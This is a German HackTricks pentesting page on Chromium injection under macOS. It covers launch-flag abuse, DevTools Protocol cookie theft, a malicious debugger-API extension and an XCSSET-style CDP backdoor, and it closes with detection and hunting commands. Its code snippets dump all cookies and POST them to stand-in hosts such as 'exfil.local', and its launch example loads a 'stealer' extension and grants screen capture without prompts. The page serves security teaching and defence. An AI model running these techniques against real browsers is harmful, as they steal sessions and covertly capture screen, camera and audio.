# <span class="translation-source-anchor" id="macos-chromium-injection"></span>Chromium-Injection unter macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Grundlegende Informationen

Chromium-basierte Browser wie Google Chrome, Microsoft Edge, Brave, Arc, Vivaldi und Opera verwenden alle dieselben Befehlszeilenoptionen, Einstellungsdateien und DevTools-Automatisierungsschnittstellen. Unter macOS kann jeder Benutzer mit GUI-Zugriff eine bestehende Browsersitzung beenden und sie mit beliebigen Flags, Erweiterungen oder DevTools-Endpunkten neu starten, die mit den Berechtigungen des Zielprozesses ausgeführt werden.

#### <span class="translation-source-anchor" id="launching-chromium-with-custom-flags-on-macos"></span>Chromium unter macOS mit benutzerdefinierten Flags starten

macOS führt pro Chromium-Profil nur eine UI-Instanz aus. Daher muss der Browser für Instrumentierungen normalerweise zwangsweise beendet werden (zum Beispiel mit `osascript -e 'tell application "Google Chrome" to quit'`). Angreifer starten ihn typischerweise über `open -na "Google Chrome" --args <flags>` neu, um Argumente einzuschleusen, ohne das App-Bundle zu verändern. Wird dieser Befehl in einen benutzerspezifischen LaunchAgent (`~/Library/LaunchAgents/*.plist`) oder einen Anmelde-Hook eingebunden, wird sichergestellt, dass der manipulierte Browser nach einem Neustart oder Abmelden erneut gestartet wird.

#### <span class="translation-source-anchor" id="--load-extension-flag"></span>Option `--load-extension`

Das Flag `--load-extension` lädt automatisch entpackte Erweiterungen (durch Kommas getrennte Pfade). Kombinieren Sie es mit `--disable-extensions-except`, um legitime Erweiterungen zu blockieren und ausschließlich die eigene Payload auszuführen. Schädliche Erweiterungen können weitreichende Berechtigungen wie `debugger`, `webRequest` und `cookies` anfordern, um DevTools-Protokolle zu nutzen, CSP-Header zu verändern, HTTPS herabzustufen oder unmittelbar nach dem Browserstart Sitzungsdaten abzugreifen.<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="--remote-debugging-port----remote-debugging-pipe-flags"></span>Flags `--remote-debugging-port` / `--remote-debugging-pipe`

Mit diesen Optionen wird das Chrome DevTools Protocol (CDP) über TCP oder eine Pipe bereitgestellt, sodass externe Tools den Browser steuern können. Google beobachtete einen weitverbreiteten Missbrauch dieser Schnittstelle durch Infostealer. Seit Chrome 136 (März 2025) werden diese Optionen für das Standardprofil ignoriert, sofern der Browser nicht mit einem nicht standardmäßigen `--user-data-dir` gestartet wird. Dies erzwingt App-Bound Encryption für echte Profile. Angreifer können jedoch weiterhin ein neues Profil erstellen, das Opfer dazu bringen, sich darin zu authentifizieren (durch Phishing oder Unterstützung bei der Behebung), und Cookies, Tokens sowie Gerätestatus für vertrauenswürdige Geräte abgreifen, oder WebAuthn-Registrierungen über CDP abgreifen.<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="--user-data-dir-flag"></span>Option `--user-data-dir`

Mit diesem Flag wird das gesamte Browserprofil (Verlauf, Cookies, Anmeldedaten, Einstellungsdateien usw.) in einen vom Angreifer kontrollierten Pfad umgeleitet. Bei aktuellen Chrome-Versionen ist dieses Flag in Verbindung mit `--remote-debugging-port` zwingend erforderlich. Außerdem bleibt das manipulierte Profil isoliert, sodass vorab erstellte Dateien `Preferences` oder `Secure Preferences` abgelegt werden können, die Sicherheitsabfragen deaktivieren, Erweiterungen automatisch installieren und Standardschemata ändern.

#### <span class="translation-source-anchor" id="--use-fake-ui-for-media-stream-flag"></span>Option `--use-fake-ui-for-media-stream`

Diese Option umgeht die Berechtigungsabfrage für Kamera und Mikrofon, sodass jede Seite, die `getUserMedia` aufruft, sofort Zugriff erhält. Kombinieren Sie sie mit Flags wie `--auto-select-desktop-capture-source="Entire Screen"`, `--kiosk` oder CDP-Befehlen wie `Browser.grantPermissions`, um unbemerkt Audio oder Video aufzunehmen, den Bildschirm freizugeben oder WebRTC-Berechtigungsprüfungen ohne Benutzerinteraktion zu bestehen.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="delivery--relaunch-patterns-seen-in-the-wild"></span>Zustellungs- und Relaunch-Muster aus der Praxis

Der Missbrauch von CDP ist häufig eine Phase der **Post-Exploitation** und nicht Teil der anfänglichen Payload. Bei einer kürzlich entdeckten Kampagne, die auf macOS-Entwickler abzielte, wurde eine manipulierte Xcode-**Buildphase `Run Script`** (`PBXShellScriptBuildPhase`) verwendet, sodass Code nur ausgeführt wurde, wenn das Opfer das Projekt **erstellte** , nicht aber beim bloßen Klonen oder Öffnen. Nach dieser ersten Ausführung infizierte die Malware auch andere `.xcodeproj`-Projektbäume, fügte bösartige Git-`pre-commit`-Hooks hinzu und durchsuchte ZIP-Archive nach weiteren Xcode-Projekten.<sup>[[3]](#references)</sup>

Bei einem Missbrauch von Chromium ist das relevant, weil der Angreifer nicht die Browser-Binärdatei selbst patchen muss. Ein kurzlebiger Buildphasen-/`osascript`-Stager kann stattdessen einen **Browser-Wrapper** installieren (LaunchAgent, Anmeldeobjekt, Dock-Eintrag, trojanisierter App-Launcher, usw.), der den legitimen Browser jedes Mal, wenn der Benutzer ihn startet, mit vom Angreifer kontrollierten Flags erneut öffnet.<sup>[[3]](#references)</sup>

> [!TIP]
> Untersuchen Sie auf Entwicklergeräten `.pbxproj`-Dateien, `.git/hooks/pre-commit` und ZIP-Archive mit `.xcodeproj` auf unerwartete Aufrufe von `curl`, `osascript` oder `xxd`, verschachtelte `base64`-Kodierung oder Logik zum erneuten Starten von Chrome.

## <span class="translation-source-anchor" id="remote-debugging--devtools-protocol-abuse"></span>Missbrauch von Remote-Debugging und dem DevTools-Protokoll

Sobald Chrome mit einem dedizierten `--user-data-dir` und `--remote-debugging-port` neu gestartet wurde, können Sie sich über CDP verbinden (z. B. mit `chrome-remote-interface`, `puppeteer` oder `playwright`) und Abläufe mit hohen Berechtigungen skripten:

- **Diebstahl von Cookies/Sitzungen:** `Network.getAllCookies` und `Storage.getCookies` geben auch HttpOnly-Werte zurück, selbst wenn die App-Bound-Verschlüsselung normalerweise den Dateisystemzugriff verhindern würde, da CDP den laufenden Browser auffordert, sie zu entschlüsseln.
- **Manipulation von Berechtigungen:** `Browser.grantPermissions` und `Emulation.setGeolocationOverride` ermöglichen es, Kamera-/Mikrofonabfragen zu umgehen (insbesondere in Kombination mit `--use-fake-ui-for-media-stream`) oder standortbasierte Sicherheitsprüfungen zu fälschen.
- **Tastenanschlag-/Skriptinjektion:** `Runtime.evaluate` führt beliebiges JavaScript im aktiven Tab aus und ermöglicht so das Abgreifen von Zugangsdaten, das Manipulieren des DOM oder das Einschleusen von Persistenz-Beacons, die auch nach einer Navigation aktiv bleiben.<sup>[[1]](#references)</sup>
- **Live-Exfiltration:** `Network.webRequestWillBeSentExtraInfo` und `Fetch.enable` fangen authentifizierte Anfragen und Antworten in Echtzeit ab, ohne Artefakte auf der Festplatte anzutasten.

```javascript
import CDP from 'chrome-remote-interface';

(async () => {
  const client = await CDP({host: '127.0.0.1', port: 9222});
  const {Network, Runtime} = client;
  await Network.enable();
  const {cookies} = await Network.getAllCookies();
  console.log(cookies.map(c => `${c.domain}:${c.name}`));
  await Runtime.evaluate({expression: "fetch('https://xfil.local', {method:'POST', body:document.cookie})"});
  await client.close();
})();
```

Da Chrome 136 CDP im Standardprofil blockiert, liefert das Kopieren des vorhandenen Verzeichnisses `~/Library/Application Support/Google/Chrome` des Opfers in einen Staging-Pfad keine entschlüsselten Cookies mehr. Bringen Sie den Benutzer stattdessen durch Social Engineering dazu, sich im instrumentierten Profil anzumelden (z. B. während einer „hilfreichen“ Support-Sitzung), oder fangen Sie MFA-Token während der Übertragung über netzwerkseitige, durch CDP gesteuerte Hooks ab.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="xcsset-style-cdp-backdoor-chain"></span>XCSSET-ähnliche CDP-Backdoor-Kette

Ein praktisches Malware-Muster sieht so aus:

1. Starten Sie das Implantat oder den Wrapper im Benutzerbereich jedes Mal neu, wenn Chrome gestartet wird.
2. Starten Sie den legitimen Browser mit `--remote-debugging-port=<port>` und unter Chrome 136+ üblicherweise mit einem dazugehörigen Nicht-Standardwert `--user-data-dir=<dir>`.
3. Starten Sie einen Hilfsprozess, der sich mit dem lokalen CDP-WebSocket verbindet und mit `Page.addScriptToEvaluateOnNewDocument` einen Hook vor dem Laden des Dokuments registriert.<sup>[[2]](#references)</sup>

Dieser Hilfsprozess kann JavaScript **vor** der Ausführung des Website-Codes einschleusen – ideal, um `window.fetch`, `XMLHttpRequest`, Wallet-Provider oder Autofill-Abläufe abzufangen, ohne Dateien auf der Festplatte zu patchen.<sup>[[3]](#references)</sup>

```javascript
await Page.enable();
await Runtime.enable();
await Page.addScriptToEvaluateOnNewDocument({
  source: `
    const oldFetch = window.fetch;
    window.fetch = async (...args) => {
      console.log('__HT__' + JSON.stringify(args[0]));
      return oldFetch(...args);
    };
  `
});
Runtime.consoleAPICalled(({args}) => { /* helper parses __HT__ */ });
```

Eine leistungsfähigere Variante macht den Browser zu einer **Host-Befehlsbrücke**: Das injizierte JavaScript gibt ein mit Trennzeichen markiertes `console.log` aus, der lokale Hilfsprozess überwacht `Runtime.consoleAPICalled` und entfernt die Markierung, führt den Rest über die Host-Shell aus (zum Beispiel mit Go-`exec.Command`) und gibt stdout/stderr über den WebSocket des Angreifers zurück. Dies erweitert die Skriptausführung auf Tab-Ebene zu einer weitgehend dateilosen Reverse-Shell.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="extension-based-injection-via-debugger-api"></span>Erweiterungsbasierte Injektion über die Debugger-API

Die 2023 veröffentlichte Studie „Chrowned by an Extension“ zeigte, dass eine bösartige Erweiterung mithilfe der `chrome.debugger`-API eine Verbindung zu jedem Tab herstellen und dieselben DevTools-Funktionen wie `--remote-debugging-port` nutzen kann.<sup>[[6]](#references)</sup> Dadurch werden die ursprünglichen Isolationsannahmen (Erweiterungen bleiben in ihrem Kontext) verletzt und Folgendes ermöglicht:

- Unbemerkter Diebstahl von Cookies und Anmeldedaten mit `Network.getAllCookies`/`Fetch.getResponseBody`.
- Änderung von Website-Berechtigungen (Kamera, Mikrofon, Geolokalisierung) und Umgehung von Sicherheitswarnseiten, sodass Phishing-Seiten Chrome-Dialoge nachahmen können.
- Manipulation von TLS-Warnungen, Downloads oder WebAuthn-Aufforderungen durch programmatisches Aufrufen von `Page.handleJavaScriptDialog`, `Page.setDownloadBehavior` oder `Security.handleCertificateError`.

Laden Sie die Erweiterung mit `--load-extension`/`--disable-extensions-except`, sodass keine Interaktion mit dem Benutzer erforderlich ist. Ein minimales Hintergrundskript, das die API für Angriffe nutzt, sieht so aus:

```javascript
chrome.tabs.onUpdated.addListener((tabId, info) => {
  if (info.status !== 'complete') return;
  chrome.debugger.attach({tabId}, '1.3', () => {
    chrome.debugger.sendCommand({tabId}, 'Network.enable');
    chrome.debugger.sendCommand({tabId}, 'Network.getAllCookies', {}, (res) => {
      fetch('https://exfil.local/dump', {method: 'POST', body: JSON.stringify(res.cookies)});
    });
  });
});
```

Die Erweiterung kann auch `Debugger.paused`-Ereignisse abonnieren, um JavaScript-Variablen auszulesen, Inline-Skripte zu manipulieren oder benutzerdefinierte Haltepunkte einzufügen, die auch nach der Navigation bestehen bleiben. Da alles innerhalb der GUI-Sitzung des Benutzers ausgeführt wird, werden Gatekeeper und TCC nicht ausgelöst. Dadurch eignet sich diese Technik besonders für Malware, die bereits im Benutzerkontext ausgeführt wird.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="detection--hunting"></span>Erkennung und Suche nach Bedrohungen

- Lösen Sie einen Alarm aus, wenn Chromium-Browser mit `--remote-debugging-port`, `--remote-debugging-pipe` oder einem verdächtigen `--user-data-dir` gestartet werden, insbesondere wenn der übergeordnete Prozess `bash`, `sh`, `osascript`, `xcodebuild` oder ein LaunchAgent-Hilfsprogramm ist.
- Achten Sie auf kurze Ausführungsketten, bei denen ein Hilfsprogramm einen lokalen CDP-WebSocket öffnet, `Page.addScriptToEvaluateOnNewDocument` registriert und anschließend eine dauerhafte ausgehende WebSocket-/HTTPS-Verbindung herstellt.
- Suchen Sie nach Brücken von der Konsole zur Shell, indem Sie Browseraktivitäten von `Runtime.consoleAPICalled` mit untergeordneten Shells oder Hilfsprozessen abgleichen, die vom Angreifer vorgegebene Befehle ausführen.
- Prüfen Sie auf Entwickler-Macs die Einträge `PBXShellScriptBuildPhase` in `.pbxproj`-Dateien, Git-`pre-commit`-Hooks, Dock-/Anmeldeobjekt-Neustartprogramme und in ZIP-Dateien enthaltene Xcode-Projekte auf die Installation von Browser-Wrappern.

```bash
ps auxww | rg 'Chrome|Brave|Edge.*(--remote-debugging-port|--remote-debugging-pipe|--user-data-dir)'
lsof -nP -iTCP -sTCP:LISTEN | rg 'Chrome|Brave|Edge'
find ~/Library/LaunchAgents /Library/LaunchAgents -name '*.plist' -exec plutil -p {} \; 2>/dev/null | rg 'remote-debugging|Google Chrome|Brave|Edge'
rg -n 'PBXShellScriptBuildPhase|curl|osascript|xxd|base64' ~/Code --glob '*.pbxproj'
```

### <span class="translation-source-anchor" id="tools"></span>Werkzeuge

- [https://github.com/breakpointHQ/snoop](https://github.com/breakpointHQ/snoop) – Automatisiert Chromium-Starts mit Payload-Erweiterungen und stellt interaktive CDP-Hooks bereit.
- [https://github.com/breakpointHQ/VOODOO](https://github.com/breakpointHQ/VOODOO) – Ähnliche Werkzeuge mit Schwerpunkt auf dem Abfangen von Datenverkehr und der Browser-Instrumentierung für macOS-Betreiber.
- [https://github.com/cyrus-and/chrome-remote-interface](https://github.com/cyrus-and/chrome-remote-interface) – Node.js-Bibliothek zum Auslesen von Chrome-DevTools-Protokolldaten (Cookies, DOM, Berechtigungen), sobald eine Instanz mit `--remote-debugging-port` läuft.

### <span class="translation-source-anchor" id="example"></span>Beispiel

```bash
# Launch an instrumented Chrome profile listening on CDP and auto-granting media/capture access
osascript -e 'tell application "Google Chrome" to quit'
open -na "Google Chrome" --args \
  --user-data-dir="$TMPDIR/chrome-privesc" \
  --remote-debugging-port=9222 \
  --load-extension="$PWD/stealer" \
  --disable-extensions-except="$PWD/stealer" \
  --use-fake-ui-for-media-stream \
  --auto-select-desktop-capture-source="Entire Screen"

# Intercept traffic
voodoo intercept -b chrome
```

Weitere Beispiele finden Sie unter den Tools-Links.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Chrome DevTools Protocol – Runtime-Domäne](https://chromedevtools.github.io/devtools-protocol/v8/Runtime/)
- [2] [Chrome DevTools Protocol – Page-Domäne](https://chromedevtools.github.io/devtools-protocol/tot/Page/)
- [3] [The Xcode Assassin Returns: Ein tiefer Einblick in die neueste XCSSET-Version – Unit 42](https://unit42.paloaltonetworks.com/xcsset-v40-malware-analysis/)
- [4] [Ron Masas (@RonMasas) auf X](https://twitter.com/RonMasas/status/1758106347222995007)
- [5] [Änderungen an den Schaltern für Remote-Debugging zur Verbesserung der Sicherheit – Chrome für Entwickler](https://developer.chrome.com/blog/remote-debugging-port)
- [6] [Von einer Erweiterung gekrönt: Missbrauch des Chrome DevTools Protocol über die Debugger-API (arXiv:2305.11506)](https://arxiv.org/abs/2305.11506)

{{#include ../../../banners/hacktricks-training.md}}
